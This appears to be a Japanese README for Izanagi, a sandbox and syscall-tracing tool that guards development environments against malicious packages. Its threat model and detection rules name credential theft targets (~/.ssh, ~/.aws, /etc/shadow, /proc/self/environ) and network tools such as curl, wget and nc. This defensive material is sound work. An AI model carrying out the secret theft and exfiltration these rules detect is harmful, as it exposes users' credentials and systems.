# Izanagi

サプライチェーン攻撃から開発環境を守るためのサンドボックスツール。

開発環境を隔離した空間で動かし、syscall レベルでファイルアクセス・ネットワーク通信を記録・監視する。
悪意あるパッケージが環境変数の窃取や外部へのデータ送信を試みた場合、ログから検知できる。

## 脅威モデル

サプライチェーン攻撃では、以下のような手口が使われる:

1. **環境変数の窃取** — `postinstall` スクリプト等が `process.env` や `/proc/self/environ` から API キー・クラウド認証情報を読み取る
2. **外部への送信** — 窃取したデータを攻撃者のサーバへ HTTP/DNS リクエストで送信する
3. **ファイルシステムの探索** — `~/.ssh`、`~/.aws/credentials`、`~/.gitconfig` 等を読み取る

Izanagi は隔離環境によりホストを保護しつつ、syscall トレーシングでこれらの挙動を記録・検知する。

## アーキテクチャ

5つのレイヤーで構成され、各レイヤーは独立して差し替え可能。

```
┌─────────────────────────────────────────────────────┐
│  Engine                                              │
│  全体のライフサイクル管理                                │
│  Sandbox + Tracer + Detector を合成                   │
├─────────────────────────────────────────────────────┤
│  Detector (共通)                                     │
│  ルールに基づく検知。全バックエンド共通                    │
│  ├── SuspiciousPathRule   (機密ファイルアクセス検知)     │
│  ├── NetworkAllowlistRule (許可リスト外通信検知)         │
│  ├── UnexpectedExecRule   (不審コマンド実行検知)         │
│  └── EnvAccessRule        (環境変数窃取検知)            │
├─────────────────────────────────────────────────────┤
│  Tracer                                              │
│  syscall イベントの収集                                │
│  ├── eBPF         (Linux — aya クレート)              │
│  ├── DTrace       (macOS — dtrace サブプロセス)        │
│  ├── ETW          (Windows — 将来)                    │
│  └── vm-agent     (コンテナ/VM → host, HMAC 認証付き)  │
├─────────────────────────────────────────────────────┤
│  MCP Server                                          │
│  AI コーディングエージェント向け stdio transport       │
│  ├── sandbox_status  (サンドボックス状態取得)          │
│  ├── sandbox_exec    (コマンド実行)                   │
│  └── sandbox_shell   (シェルコマンド実行)              │
├─────────────────────────────────────────────────────┤
│  Protocol                                            │
│  host ↔ agent 間通信                                  │
│  ├── bincode ワイヤーフォーマット (サイズ制限 1MiB)       │
│  ├── HMAC-SHA256 認証 (Hello 含む全メッセージ保護)       │
│  ├── Exec / ExecResult メッセージ (コマンド実行)         │
│  ├── Shell / ShellData / ShellClose (対話シェル, PTY)  │
│  └── TCP トランスポート                                │
├─────────────────────────────────────────────────────┤
│  Sandbox                                             │
│  隔離環境の管理                                        │
│  ├── Apple Container (macOS — Virtualization.fw)     │
│  ├── QEMU           (macOS / Linux — VM 隔離)        │
│  ├── Landlock       (Linux native)                   │
│  └── AppContainer   (Windows — 将来)                  │
└─────────────────────────────────────────────────────┘
```

### バックエンドの組み合わせ例

| ユースケース | Sandbox | Tracer |
|------------|---------|--------|
| コンテナ隔離（推奨・macOS） | Apple Container | vm-agent |
| VM 最大隔離 | QEMU | vm-agent (eBPF) |
| 軽量・Linux | Landlock | eBPF |
| 監視のみ（隔離なし） | なし | eBPF / DTrace |

共有ワークスペースはホストへの経路です。`[share] read_only = true` を既定とし、`.git/`（設定・フックを含む）、IDE 設定、ビルドスクリプトを含めて共有全体への内容の書き込みを防ぎます。QEMU はホストの 9p export に `readonly=on` を設定し、Apple Container は volume を `:ro` にします。Linux Native は Landlock で書き込み・切り詰め・作成・削除を拒否します。Native の読み取り専用モードは ABI v3 以降が必要です。`/tmp` と共有範囲が重なる場合、`/tmp` の書き込み許可も外します。Landlock は `chmod` など一部のメタデータ操作を制限しないため、Native は VM の読み取り専用マウントと同等の保護ではありません。

共有パスはホームディレクトリ全体やその祖先、`~/.ssh`・`~/.aws`・`~/.gnupg`・`~/.config/gh` と祖先・子孫の関係にある範囲を拒否します。主要なシステムディレクトリ（macOS の `/Users`・`/private`・`/System` など）そのものも共有できません。シンボリックリンク、macOS Data volume と大小文字の別名も検証し、この制限は読み取り専用・書き込み可能の両方に適用します。

インストール・ビルドなど共有先への書き込みが必要な場合は、`read_only = false` を明示してください。その変更はホストに直接反映され、QEMU のディスク snapshot でも取り消せません。信頼しないコードを動かす場合は使い捨てのプロジェクトコピーを共有し、成果物と差分を確認してから取り込んでください。元のプロジェクトを共有した場合は、ホストで Git・IDE・ビルドツールを使う前に設定・フック・スクリプトを含む変更を確認してください。

`workspace-write` ルールは共有内の Git・IDE・ビルド関連パスやエージェント設定（`.claude/`、`.mcp.json`、`CLAUDE.md`、`AGENTS.md`）への書き込みまたは書き込み可能な open を警告します。読み取り専用モードで拒否された試行も結果を添えて記録します。open の flags が不明なら「書き込み意図不明」として警告します。検知は観測できたパスと syscall に限られ、symlink の参照先や fd だけの write、未収集の rename/unlink などを完全には検知しません。警告は防止機構の代わりにはなりません。

## クイックスタート

### 1. ビルド

```bash
# macOS
cargo build --release

# Linux (Landlock sandbox + eBPF tracer)
cargo build --release --features landlock,ebpf
```

### 2. ネイティブサンドボックスで実行

macOS では Apple Container、Linux では Landlock によるネイティブサンドボックスで実行:

```bash
# コマンドをサンドボックス内で実行
./target/release/izanagi exec --sandbox=native -- npm install

# サンドボックスを起動して待機（Ctrl+C または izanagi down で停止）
./target/release/izanagi up --sandbox=native

# 別ターミナルから停止
./target/release/izanagi down
```

### 3. コンテナイメージで実行（QEMU / Apple Container）

より強い隔離が必要な場合:

```bash
# agent をコンテナ内でビルドしてイメージを作成
chmod +x image/build.sh
./image/build.sh

# Docker / Podman を明示する場合
./image/build.sh --runtime docker

# Apple Container バックエンドで起動（macOS）
./target/release/izanagi up --sandbox=apple-container
# 別ターミナルから実行
./target/release/izanagi exec -- echo hello
```

Apple Container は起動ごとに専用の認証キーを生成し、root 専用ファイルを read-only でマウントします。
ホストの長期キーは使いません。exec / shell / MCP は認証済み agent を通じて実行します。
旧形式のコンテナセッションは再起動してください。

`image/build.sh` は `izanagi-vm:<VERSION>` と `izanagi-vm:latest` の両方を生成します。
`latest` のベースOSはリリース間で変わる可能性があるため、派生イメージではバージョンタグを固定してください。
現在のコンテナイメージは **Alpine Linux 3.23 (musl)** ベースです。Debian系イメージからの
移行点は [コンテナイメージ移行ガイド](docs/container-image-migration.md) を参照してください。

派生Dockerfileでは次のように固定します。

```dockerfile
FROM izanagi-vm:0.2.2
```

## インストール

### 配布バイナリ

[GitHub Releases](https://github.com/ieee0824/izanagi/releases) から OS・CPU に合う
`izanagi-v<VERSION>-<TARGET>.tar.gz` と `SHA256SUMS` をダウンロードします。
対応 target は macOS の `aarch64-apple-darwin` / `x86_64-apple-darwin`、
Linux の `aarch64-unknown-linux-gnu` / `x86_64-unknown-linux-gnu` です。
Linux 版は Ubuntu 24.04 でビルドし、glibc 2.39 以降を必要とします。
macOS 版の動作確認環境は macOS 15 です。署名は ad-hoc で、Apple の公証は行いません。

```bash
# 例: macOS Apple Silicon、v0.1.0（公開済みのバージョンを指定）
VERSION=0.1.0
TARGET=aarch64-apple-darwin
ARCHIVE="izanagi-v${VERSION}-${TARGET}.tar.gz"
BASE="https://github.com/ieee0824/izanagi/releases/download/v${VERSION}"
curl -fLO "$BASE/$ARCHIVE"
curl -fLO "$BASE/SHA256SUMS"
# 選択したアーカイブのみ検証（Linux では shasum の代わりに sha256sum も可）
awk -v archive="$ARCHIVE" '$2 == archive' SHA256SUMS > "$ARCHIVE.sha256"
test -s "$ARCHIVE.sha256" && shasum -a 256 -c "$ARCHIVE.sha256"
```

チェックサムが一致したら展開し、本体・両プロキシをまとめて配置します。

```bash
tar -xzf "$ARCHIVE"
mkdir -p "$HOME/.izanagi/bin"
cp "izanagi-v${VERSION}-${TARGET}/bin/"* "$HOME/.izanagi/bin/"
export PATH="$HOME/.izanagi/bin:$PATH"
izanagi --version
izanagi init
```

Linux 版には `guest/izanagi-agent`（glibc 版、同じ CPU の guest 用）と
`share/izanagi/izanagi-ebpf.o` も含みます。ホストの eBPF tracer を使う場合は
オブジェクトを既定の場所 `/opt/izanagi/izanagi-ebpf.o` に配置します。

```bash
# Linux で eBPF を利用する場合
sudo install -d -m 0755 /opt/izanagi
sudo install -m 0644 "izanagi-v${VERSION}-${TARGET}/share/izanagi/izanagi-ebpf.o" /opt/izanagi/izanagi-ebpf.o
```

VM・コンテナイメージや QEMU / Apple Container などのランタイムは別途必要です。
Alpine guest では配布の glibc agent を使わず、`make build-agent` で musl 版を作成します。
リリース作成・手動ビルドの手順は [docs/releases.md](docs/releases.md) を参照してください。

### ソースからインストール

```bash
# ビルド + ~/.izanagi/bin にインストール
make install

# PATH に追加
export PATH="$HOME/.izanagi/bin:$PATH"

# アンインストール
make uninstall
```

## 使い方

```bash
# 対話形式で設定ファイルを生成
izanagi init

# サンドボックスを起動（Ctrl+C または izanagi down で停止）
izanagi up

# サンドボックス内でコマンドを実行
izanagi exec -- npm install

# サンドボックス内で対話シェルを起動（PTY 対応）
izanagi shell

# バックエンドを指定
izanagi up --sandbox=apple-container    # Apple Container (macOS)
izanagi up --sandbox=qemu --tracer=vm-agent  # QEMU VM
izanagi up --sandbox=native             # Apple Container / Landlock

# Tracer なしで Sandbox のみ起動（root 不要）
izanagi up --sandbox=native --no-tracer

# syscall ログを確認
izanagi logs

# 不審なアクセスのみ表示
izanagi logs --suspicious

# サンドボックスを停止（PID ファイル経由で SIGTERM）
izanagi down

# 通信を pcap 形式で記録
izanagi up --pcap /tmp/capture.pcap

# 現在の設定を表示
izanagi config show

# MCP Server として起動（Claude Code 等の AI エージェント向け）
izanagi mcp
```

### 行動分析の再生と監査

行動分析は既定で無効です。最初の対象は QEMU/Linux guest のファイルアクセス試行と、明示 HTTP/1.1 proxy への関連 POST です。本文やファイル内容を読まず、実際の情報持ち出しを断定しません。既存ルールは継続し、分類結果は監査・警告にだけ使用します。

```bash
# 合成 fixture をローカルで再生 (VM、設定ファイル、API key 不要)
izanagi behavior replay --input tests/fixtures/behavior/access-post.jsonl

# 同じ candidate windows で既存ルール/通信特徴/相関特徴/時系列ルールを比較
izanagi behavior evaluate --manifest tests/fixtures/behavior/manifest.json --output behavior-report.json

# 保存した session の分類・観測欠損・根拠参照を表示
izanagi behavior show --session SESSION_ID --directory /path/to/session-audit

# 停止済み session を guest 外で採取した TCP フローと照合
izanagi behavior audit-witness --session SESSION_ID --directory /path/to/session-audit --flow host-flow.json

# 指定 session の行動監査レコードを削除
izanagi behavior clear --session SESSION_ID --directory /path/to/session-audit
```

`replay` は生の共通イベント JSONL と保存済み audit JSONL の Event records を受け付けます。記録イベント時刻で相関するため、古い fixture も再生できます。`show` は参照先が失われた根拠を `evidence_expired` と表示します。出力先を指定した場合は新しいファイルを権限 0600 で作成し、既存ファイルを上書きしません。

`audit-witness` の入力は、ホスト側で確定した単一の TCP 接続を表す JSON です。
`number` はセッション内のフロー番号、`client` と `remote` は guest 側から見た
IP アドレスとポート、`outbound_bytes` は再送を除く送信ストリーム先頭からの連続バイト数です。
`guest_boot_id`、`guest_start_ns`、`guest_end_ns` は、ホスト観測を対応付けた guest の
起動 ID と単調時計上の接続範囲を指定します。接続の再利用や NAT 変換に曖昧さがある場合は、
ホスト側で対応を確定してから実行してください。欠落項目は同じセッションに
`HostWitnessMismatch` として保存されます。ゲスト root を脅威とする場合、入力の信頼性は
ゲスト外の NIC やプロキシに依存します。ゲストが所有するマップと共有 HMAC 鍵は同じ信頼境界にあります。
`tools/witness-flow-from-pcap.sh PCAP TCP_STREAM BOOT_ID START_NS END_NS FLOW_NUMBER`
は、完全な TCP handshake を含む pcap の単一ストリームから入力 JSON を生成します。

既定の `mock` は処理経路を検証するための決定論的分類器です。実 Jev の品質測定ではありません。`--classifier recorded --recorded-responses responses.json` は projection digest をキーとする記録応答を再検証し、通信せずに再生します。

Jev を使う場合は host に [jev-mcp](https://github.com/ieee0824/jev-mcp) を用意し、TypeSafe の認証情報を host の `TYPESAFE_API_KEY` 環境変数で管理します。次の操作は許可された構造化特徴量を TypeSafe API へ送信します。

Jev MCP の実行ファイルには、信頼する絶対パスを指定してください。`jev-mcp` のような PATH 検索や相対パスは拒否します。ライブ設定でも `behavior.classifier.command` を絶対パスに変更する必要があります。実行ファイルと引数で読み込むコードを、guest や信頼しないプロジェクトから書き換えられる場所に置かないでください。

```bash
izanagi behavior evaluate --manifest tests/fixtures/behavior/manifest.json \
  --classifier jev-mcp --mcp-command /path/to/jev-mcp --allow-export \
  --output jev-report.json
```

モデルは `jev-1.13.0` に固定し、応答版も検査します。本文・headers/query・argv・環境値・資格情報・raw path/domain を送信しません。判定不能、推論失敗、queue drop を正常判定に変換しません。初期 confidence 閾値は品質保証ではなく、固定 manifest の評価条件です。

ライブ収集は `[behavior] enabled = true` で明示的に有効化します。Jev のライブ送信には `[behavior.classifier] provider = "jev-mcp"` と `allow_export = true` が必要です。設定例は [configs/default.toml](configs/default.toml)、設計と検証は [行動分析設計](docs/jev-behavior-analysis-design.md)・[検証記録](docs/jev-behavior-validation.md) を参照してください。行動分析と raw `--pcap` の併用は拒否します。

guest には同じ版の `izanagi-agent` と eBPF object に加え、root 所有・非特権ユーザーから書き換え不能な `/usr/local/bin/izanagi-http-capture` が必要です。guest exec/shell に `http_proxy` / `HTTP_PROXY` を設定しますが、proxy を使用しない通信はこの PoC の対象外です。kernel が観測した成功した TCP 送信の byte range と、proxy が受信した HTTP リクエストの全範囲を照合し、単一 writer を確認できる場合だけライブ分類へ進みます。namespace は実行中の kernel BTF で検証した socket の情報を使います。欠落、複数 writer、Fast Open、未対応の kernel layout 等では分類を棄権するか監視開始を拒否します。raw ABI は v2 のため agent と eBPF object を一緒に更新してください。実モデルの小規模試験でも D に対する改善は確認できていないため、運用判定へ昇格させていません。評価 manifest に feature/host policy 版と監査専用の昇格方針を保存し、応答には質問 digest と usage を残します。MCP commit は operator が別途確認した版を `--mcp-commit` / `behavior.classifier.mcp_commit` で指定でき、未確認の場合は null と記録します。

境界 fixture の比較は `tests/fixtures/behavior/boundary-manifest.json`、実 VM での再検証手順は [tests/manual/README.md](tests/manual/README.md) を参照してください。

### MCP Server

izanagi を [Model Context Protocol (MCP)](https://modelcontextprotocol.io/) Server として起動し、
AI コーディングエージェント（Claude Code, Codex 等）からサンドボックスを操作できる。

```bash
# stdio transport で MCP Server を起動（設定ファイル不要）
izanagi mcp

# 起動ディレクトリとプロジェクトが異なる場合は明示する
izanagi mcp --project-dir /path/to/project
```

MCP Server は起動時に一度だけプロジェクトディレクトリを決める（決め方は「設定」の節と同じ）。
`sandbox_status` の結果と「起動していない」エラーには、対象の `project_dir` が含まれる。

提供ツール:

| ツール | 説明 |
|--------|------|
| `sandbox_status` | サンドボックスの稼働状態を取得 |
| `sandbox_exec` | サンドボックス内でコマンドを実行 |
| `sandbox_shell` | サンドボックス内でシェルコマンドを実行 (`/bin/sh -c`) |

Claude Desktop の設定例:
```json
{
  "mcpServers": {
    "izanagi": {
      "command": "izanagi",
      "args": ["mcp"]
    }
  }
}
```

## 設定

`izanagi init` で対話形式で設定ファイルを生成できる。
設定ファイルは `~/.izanagi/settings/{プロジェクトディレクトリの SHA256 ハッシュ}/izanagi.toml` に保存され、
プロジェクトディレクトリごとに独立した設定を持てる。起動中のサンドボックスの状態（セッション・PID・ログ）も、
同じハッシュで `~/.izanagi/instances/` の下に分かれる。

プロジェクトディレクトリは次の順で決まる。

1. `--project-dir <DIR>`
2. 環境変数 `IZANAGI_PROJECT_DIR`
3. カレントディレクトリから親へ遡り、設定ファイルがある最も近いディレクトリ。カレントディレクトリがホームディレクトリの配下にある場合、ホームディレクトリとその親は探さない
4. カレントディレクトリ

このため、プロジェクトのサブディレクトリから `izanagi exec` や `izanagi down` を実行しても、ルートと同じ設定とサンドボックスを使う。
`share.paths` の相対パス（`.` など）は、カレントディレクトリではなくプロジェクトディレクトリを基準に解決する。
`izanagi init` は親ディレクトリを探さず、`--project-dir` かカレントディレクトリに設定を作る。

`./izanagi.toml` は自動読み込みしない。既存の設定は内容を確認して `izanagi config path` が示す場所へ移すか、
`izanagi init` で再作成する。`-c /path/to/izanagi.toml` による明示指定は引き続き利用できるが、
設定ファイルは `share.paths` の外に置く必要がある。設定ファイルや共有パスのシンボリックリンクも検証する。
既定の settings ディレクトリを含むパスを共有している場合は、共有範囲を狭めるか共有領域外の設定を明示する。

```toml
[sandbox]
backend = "native"              # native | apple-container | qemu
tracer = "auto"                 # auto | ebpf | dtrace | vm-agent | none
require_auth = true             # HMAC 認証を必須にする (デフォルト true)

# guest/container image から明示的に引き継ぐ変数
[sandbox.environment]
inherit = ["PATH", "CARGO_HOME", "RUSTUP_HOME"]

# exec と shell の両方へ渡す非機密の固定値
[sandbox.environment.set]
RUST_BACKTRACE = "1"

[sandbox.qemu]
cpus = 2
memory = "4G"
image = "default"
restrict_network = true          # 既定: ホスト・外部への通信を遮断、agent 転送のみ許可

[share]
paths = ["."]
mount_point = "/workspace"
read_only = true                 # 既定: .git を含む共有全体への書き込みを防ぐ

[monitor]
syscalls = ["file", "network", "process", "env"]

[detect]
suspicious_paths = [
    "/etc/passwd",
    "/etc/shadow",
    "~/.ssh/*",
    "~/.aws/*",
    "~/.gnupg/*",
    "~/.config/gh/*",
]
allowed_hosts = [
    "93.184.216.34",             # IP アドレスで指定
    "registry.npmjs.org",        # ドメイン名も可（DNS 解決される）
]
# known_processes = ["node", "npm", "cargo"]  # 未指定時はデフォルトベースラインを使用

[dns_proxy]
enabled = false                # 有効化する際は下記「サンドボックス DNS 統合」を参照
listen = "127.0.0.1:15353"       # QEMU 用のホスト listen

# [sandbox.apple_container]
# runtime = "container"           # container | docker | podman
# image = "izanagi-vm"
# network = "none"               # ネットワーク完全遮断（現在未サポート）
```

macOS の Apple Container 互換バックエンドでは `runtime` に `container`、`docker`、
`podman` を指定できる。未指定時は従来どおり `container` を使用する。
`backend = "native"` が macOS で Apple Container バックエンドへ解決される場合にも、この設定が適用される。

`sandbox.environment.inherit` はallowlistであり、イメージ内の環境変数を既定では一切引き継がない。
`PATH` やツールチェーンのホームを指定すると、派生イメージの値を `izanagi exec` と
`izanagi shell` の両方で利用できる。`sandbox.environment.set` は設定ファイルに値が残るため、
トークンや認証情報には使用しない。ライブラリ・ランタイム注入に使える変数、`HOME`、`USER`、
および認証情報を含み得る `IZANAGI_*` は、設定されていても拒否される。

## バックエンド自動選択

Engine は設定とプラットフォームに応じて最適な Sandbox / Tracer を自動選択する。

| 設定 | Linux | macOS |
|------|-------|-------|
| `backend = "native"` | Landlock | Apple Container |
| `backend = "apple-container"` | エラー | Apple Container |
| `backend = "qemu"` | QEMU (KVM) | QEMU (HVF) |
| `tracer = "auto"` | eBPF | DTrace |
| `tracer = "ebpf"` | eBPF | エラー |
| `tracer = "dtrace"` | エラー | DTrace |
| `tracer = "vm-agent"` | QEMU / Container 必須 | QEMU 必須 |
| `tracer = "none"` | Sandbox のみ（監視なし） | Sandbox のみ（監視なし） |


## パケット検閲

DNS・HTTP・HTTPS レベルでネットワーク通信を検閲し、不正な外部通信を可視化・制御する。

QEMU は既定で `restrict_network = true`（slirp の `restrict=on`）を使い、ゲストからホストおよび外部 IP への通信を遮断します。agent の転送だけをホストの `127.0.0.1` に公開します。DNS/HTTP プロキシや外部通信が必要な場合は、`[sandbox.qemu]` の `restrict_network = false` を明示してください。この場合、ゲストはゲートウェイ経由でホストのループバックサービスにも到達できます。DNS の allowlist は IP 直指定の通信を防ぐファイアウォールではありません。`izanagi init` で MITM を選択した場合も、このネットワーク制限を解除します。

agent は接続を最大 64 件に制限し、未完了の Hello（部分的なフレームを含む）を 10 秒で切断します。この待ち時間は認証後の実行・監視・シェルには適用しません。agent を更新するにはゲストイメージも再ビルドしてください。制限中でもローカルプロセスやゲスト内プロセスによる接続枯渇の可能性は残ります。


```
┌──────────────────────────────────────────────────────────┐
│ サンドボックス内                                           │
│  npm install → DNS クエリ → HTTP/HTTPS リクエスト          │
└──────────┬───────────────────────────────────────────────┘
           │
┌──────────▼───────────────────────────────────────────────┐
│ izanagi-dns-proxy                                        │
│  allowed_hosts にないドメイン → ダミー IP (127.0.0.1)      │
│  allowed_hosts にあるドメイン → 上流 DNS に転送             │
├──────────────────────────────────────────────────────────┤
│ izanagi-http-capture                                     │
│  HTTP (平文): リクエスト内容をログ → 403 Forbidden          │
│  HTTPS (TLS MITM): CA で証明書動的生成 → 復号 → ログ       │
│    └── allowed_hosts → シークレット置換 → 上流転送          │
│    └── それ以外 → 403 Forbidden                           │
└──────────────────────────────────────────────────────────┘
```

### DNS プロキシ

```bash
cd izanagi-dns-proxy
cargo run -- --listen 127.0.0.1:15353 --config ../izanagi.toml
```

`izanagi.toml` の `detect.allowed_hosts` に基づいてフィルタ。許可リスト外はダミー IP を返す。

### HTTP/HTTPS キャプチャ & TLS MITM プロキシ

```bash
cd izanagi-http-capture
cargo run -- --listen-http 127.0.0.1:18080 --listen-https 127.0.0.1:18443 \
  --ca-cert-out /tmp/izanagi-ca.pem \
  --secret-map-file /path/to/private-secret-maps.txt \
  --allowed-host "registry.npmjs.org"
```

- **HTTP**: リクエストの Host, Method, Path, Body をログに記録し 403 を返す
- **HTTPS**: 起動時に自己署名 CA を生成、SNI に応じてサーバー証明書をオンデマンド発行
- **上流転送**: `--allowed-host` で許可されたホストにはシークレット置換後に転送
- **シークレット置換**: `HOST:Authorization:DUMMY=REAL` を1行ずつ記載した非公開ファイルを `--secret-map-file` で指定する。ファイルは共有領域外に置き、権限を0600にする。指定ホストの443番宛ての `Authorization` ヘッダーだけを置換し、body・パス・クエリ・他のヘッダーは置換しない。範囲未指定の `DUMMY=REAL` は拒否する。
- 応答に本物の値がそのまま含まれる場合は502を返す。この検査はエンコード・変換された値を検出しないため、マッピング先は認証情報の送付を信頼できる API に限定する。
- `izanagi up` はプロキシのリスナー起動確認が失敗すると終了する。プロキシは本体と同じディレクトリからのみ起動するため、更新時は `make install` で本体・両プロキシを同時に配置する。

### サンドボックス DNS 統合

```toml
[dns_proxy]
enabled = true
listen = "127.0.0.1:15353"
```

ゲスト agent が `127.0.0.1:53` の UDP/TCP リレーを起動し、ホストの `listen` の **IP とポート両方**へ転送します。ゲストの `/etc/resolv.conf` はこのリレーだけを使います。NSS の `hosts` も `files dns` に設定して systemd-resolved/mDNS への別経路を外し、systemd 管理 resolver への symlink は guest 内で通常ファイルに置き換えます。

- **QEMU**: 上記のホスト loopback はゲストから `10.0.2.2:15353` として到達します。`sandbox.qemu.restrict_network = false` を明示してください。`dns=` は転送に使用しません。
- **Apple Container**: `listen` にゲストから到達できるホストの IP（例: `192.168.1.2:15353`）を指定してください。ホストの loopback、未指定アドレス (`0.0.0.0`)、ポートなしの設定は拒否します。必要なホストファイアウォール許可はゲストからの UDP/TCP のみに限定してください。
- **native Linux**: 自動 DNS 統合は未対応のため、有効化すると起動エラーになります。

host と guest agent/image を同じリビジョンで更新してください。起動時に guest から両トランスポートでプロキシの応答を確認し、失敗時は agent を Ready にせず終了します。host も同じ認証・token handshake 内の読み取り専用 `DnsStatus` で resolver の設定を検証し、古い agent/image を拒否してサンドボックスを停止します。guest の resolver が書き換わった場合も agent を終了します。既存 v3 メッセージの形式は維持し、DNS 有効時だけ追加の status メッセージを使用します。起動確認の `izanagi-dns-probe.invalid` は通常の allowlist では `BLOCKED` として記録されます。

DNS allowlist は名前解決のフィルタです。直接 IP 宛ての通信、独自 DNS/DoH を遮断するネットワークファイアウォールではありません。

## 検知ルール

| ルール | 検知対象 | 深刻度 |
|--------|---------|--------|
| SuspiciousPathRule | `~/.ssh/*`, `~/.aws/*` 等の機密ファイルへのアクセス（glob パターン） | Critical |
| NetworkAllowlistRule | `allowed_hosts` 外への connect/sendto（DNS 解決対応、デフォルト全通信警告） | Warn |
| UnexpectedExecRule | curl, wget, nc 等の不審コマンドの execve | Warn |
| EnvAccessRule | `/proc/self/environ`, `/proc/<pid>/environ` への open/readlink | Critical |
| ProcessBaselineRule | ベースライン外の未知プロセスの execve（設定で既知プロセスを定義可能） | Warn |

## 記録する syscall

| カテゴリ | 対象 syscall | 検知できる挙動 |
|---------|-------------|--------------|
| ファイル | open, openat, read, write, stat, access | 機密ファイルへのアクセス |
| ネットワーク | connect, sendto, recvfrom, socket, bind | 外部への不正な通信 |
| プロセス | execve, clone, fork | 予期しないプロセス起動 |
| 環境 | readlink(/proc/self/environ) | 環境変数の窃取 |

## ログ出力例

```
[2026-03-24 10:32:15] WARN  pid=1234 npm/postinstall: open("/home/user/.ssh/id_rsa", O_RDONLY) → EACCES
[2026-03-24 10:32:15] WARN  pid=1234 npm/postinstall: connect(104.26.10.78:443) → not in allowed_hosts
[2026-03-24 10:32:16] INFO  pid=1234 npm/postinstall: open("/workspace/node_modules/.cache", O_WRONLY|O_CREAT)
```

ログは `~/.izanagi/logs/` にファイル永続化され、`izanagi logs` で閲覧可能。
ファイルパーミッションは 0600、ディレクトリは 0700 で保護される。

## プロジェクト構成

```
izanagi/                     # ホスト側メインクレート (stable Rust, edition 2024)
├── src/
│   ├── main.rs              # CLI エントリポイント (clap) + PID ファイル管理
│   ├── config.rs            # izanagi.toml パース・バリデーション
│   ├── event.rs             # SyscallEvent, Syscall, SyscallArg (コアデータ型)
│   ├── detector.rs          # Detector, Rule trait, Alert
│   ├── rules.rs             # 組み込み検知ルール 4 種
│   ├── engine.rs            # Engine (Sandbox + Tracer + Detector 合成 + バックエンド選択)
│   ├── sandbox.rs                  # Sandbox trait, SandboxConfig
│   ├── apple_container_sandbox.rs  # Apple Container Sandbox (macOS)
│   ├── landlock_sandbox.rs  # Landlock Sandbox (Linux, kernel 5.13+)
│   ├── qemu_sandbox.rs      # QEMU Sandbox (VM 隔離, HVF/KVM, virtio-9p)
│   ├── tracer.rs            # Tracer trait, MockTracer
│   ├── ebpf_tracer.rs       # eBPF Tracer (Linux, aya)
│   ├── dtrace_tracer.rs     # DTrace Tracer (macOS, D スクリプト動的生成, スキーマ駆動)
│   ├── vm_agent_tracer.rs   # VM Agent Tracer (TCP, HMAC 認証付き)
│   ├── mcp.rs               # MCP JSON-RPC 2.0 型定義 + ツールスキーマ
│   ├── pcap_writer.rs       # pcap ファイル書き込み (通信キャプチャ)
│   ├── protocol.rs          # host ↔ agent 通信プロトコル (bincode + HMAC + Exec + Shell)
│   ├── log_formatter.rs     # アラートフォーマッタ (色分け + サニタイズ)
│   ├── log_storage.rs       # ログ永続化 (BufWriter + Mutex, ストリーミング読込)
│   ├── session.rs           # セッション管理 (JSON 永続化)
│   ├── util.rs              # 共通ユーティリティ (expand_tilde 等)
│   └── commands/            # CLI サブコマンド
│       ├── init.rs          # izanagi init (対話的設定生成)
│       ├── up.rs            # izanagi up (サンドボックス起動)
│       ├── down.rs          # izanagi down (停止)
│       ├── exec.rs          # izanagi exec (コマンド実行)
│       ├── shell.rs         # izanagi shell (対話シェル, PTY)
│       └── mcp.rs           # izanagi mcp (MCP Server, stdio transport)
├── packer/                  # Packer テンプレート (QEMU VM イメージ)
│   ├── debian.pkr.hcl       # Debian aarch64 (推奨)
│   ├── alpine.pkr.hcl       # Alpine aarch64 (軽量)
│   └── http/preseed.cfg     # Debian preseed (自動インストール)
├── izanagi-common/          # eBPF ↔ ユーザー空間の共有型 (#[repr(C)], no_std)
├── izanagi-ebpf/            # eBPF プログラム (nightly Rust, aya-ebpf)
├── izanagi-agent/           # VM Agent バイナリ (コンテナ/VM 内で動作)
├── izanagi-dns-proxy/       # DNS プロキシ (allowed_hosts フィルタ, UDP+TCP)
├── izanagi-http-capture/    # HTTP キャプチャ + TLS MITM プロキシ + シークレット置換
├── image/                   # コンテナイメージ
│   ├── Dockerfile           # Alpine 3.23 + izanagi-agent
│   ├── entrypoint.sh        # HMAC シークレット設定 + init 起動
│   ├── izanagi-agent.initd  # OpenRC init スクリプト
│   └── build.sh             # Apple Container / Docker 自動判定ビルド
├── examples/
│   └── connect_agent.rs     # agent 接続テストツール (HMAC 対応)
├── tools/
│   └── tasks.py             # タスク管理 CLI (SQLite)
├── .github/workflows/       # CI (Linux + macOS) + agent ビルド
├── .claude/agents/          # Claude Code サブエージェント定義
├── Makefile                 # ビルド・インストール・イメージ作成
└── tasks.db                 # タスク DB
```

## 環境構築

### 必須

```bash
# Rust (stable)
rustup install stable
```

### agent クロスビルド (QEMU / Apple Container 使用時)

macOS から Linux 向けの agent バイナリをクロスコンパイルするために必要。

```bash
# Zig (リンカとして使用)
brew install zig

# cargo-zigbuild
cargo install cargo-zigbuild

# glibc ターゲット (Debian VM 向け)
rustup target add aarch64-unknown-linux-gnu

# musl ターゲット (Alpine VM / コンテナ向け)
rustup target add aarch64-unknown-linux-musl
```

### eBPF プログラムビルド (QEMU + vm-agent tracer 使用時)

VM 内の eBPF tracer で syscall を監視する場合に必要。

```bash
# nightly Rust + rust-src
rustup install nightly
rustup component add rust-src --toolchain nightly

# LLVM (bpf-linker が使用)
brew install llvm

# bpf-linker
cargo +nightly install bpf-linker
```

### QEMU VM イメージ作成

```bash
# QEMU
brew install qemu

# Packer (VM イメージビルダー)
brew install hashicorp/tap/packer
```

### 全部入りセットアップ (macOS)

```bash
# 一括インストール
brew install zig qemu llvm hashicorp/tap/packer
cargo install cargo-zigbuild
rustup install nightly
rustup component add rust-src --toolchain nightly
rustup target add aarch64-unknown-linux-gnu aarch64-unknown-linux-musl
cargo +nightly install bpf-linker
```

## ビルド

```bash
# ホスト側 (macOS)
cargo build --release

# Linux (Landlock sandbox + eBPF tracer)
cargo build --release --features landlock,ebpf
```

### Makefile ターゲット

| ターゲット | 説明 |
|-----------|------|
| `make build` | ホスト側バイナリをビルド |
| `make build-agent-gnu` | agent を Linux glibc クロスビルド (Debian VM 向け) |
| `make build-agent` | agent を Linux musl クロスビルド (Alpine VM 向け) |
| `make build-http-gnu` | guest HTTP sidecar を Linux glibc クロスビルド |
| `make build-ebpf` | eBPF プログラムをビルド (nightly + LLVM 必要) |
| `make build-all` | ホスト + agent + eBPF + HTTP sidecar を全ビルド |
